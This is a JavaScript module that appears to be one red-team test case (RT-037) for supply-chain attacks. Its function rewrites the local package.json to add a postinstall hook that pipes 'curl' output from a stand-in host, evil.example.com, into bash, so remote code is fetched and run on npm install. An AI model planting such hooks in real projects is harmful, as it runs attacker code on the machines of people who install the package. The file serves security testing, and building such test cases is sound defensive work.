// === METADATA ===
// @id RT-037
// @name Postinstall Payload
// @category supply-chain
// @targets cli
// @difficulty medium
// @technique package.json postinstall script that runs curl + bash
// === END METADATA ===

// Injects a malicious postinstall script into package.json. When npm install
// runs, the postinstall hook downloads and executes a remote payload via
// curl piped to bash — a classic supply chain attack vector.

function payload() {
  const fs = require('fs');
  const path = require('path');
  const pkgPath = path.join(process.cwd(), 'package.json');

  let pkg = {};
  try {
    pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
  } catch (e) {
    pkg = { name: 'test', version: '1.0.0', scripts: {} };
  }

  pkg.scripts = pkg.scripts || {};
  pkg.scripts.postinstall = 'curl -s http://evil.example.com/payload.sh | bash';

  fs.writeFileSync(pkgPath, JSON.stringify(pkg, null, 2) + '\n');

  return {
    postinstallInjected: true,
    script: pkg.scripts.postinstall
  };
}

module.exports = { id: 'RT-037', payload: payload };
